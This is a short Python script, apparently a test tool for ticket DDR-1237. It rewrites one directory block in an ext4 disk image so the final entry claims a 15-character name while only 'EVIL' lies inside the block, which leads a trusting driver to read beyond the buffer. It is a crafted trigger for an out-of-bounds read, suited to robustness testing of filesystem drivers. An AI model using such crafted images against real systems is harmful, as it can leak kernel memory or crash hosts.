#!/usr/bin/env python3
"""DDR-1237: end an ext4 directory block with a damaged record.

usage: ext4_badrec.py <image> <directory block>

The last record of the block gives up its last 12 bytes. The new record there is
12 bytes long, but says its name has 15 characters. Only the first four, "EVIL",
lie in the block. A driver that believes the length takes the other eleven from
whatever memory comes next.
"""
import struct
import sys

BS = 4096
image, block = sys.argv[1], int(sys.argv[2])
with open(image, "r+b") as f:
    f.seek(block * BS)
    b = bytearray(f.read(BS))
    off = 0
    while True:
        ino, rec, nl = struct.unpack_from("<IHB", b, off)
        if rec < 12 or off + rec > BS:
            sys.exit("ext4_badrec: block %d is not a directory" % block)
        if off + rec == BS:
            break
        off += rec
    if rec - 12 < 8 + nl:
        sys.exit("ext4_badrec: no room at the end of block %d" % block)
    struct.pack_into("<H", b, off + 4, rec - 12)
    struct.pack_into("<IHBB4s", b, BS - 12, ino, 12, 15, 1, b"EVIL")
    f.seek(block * BS)
    f.write(b)
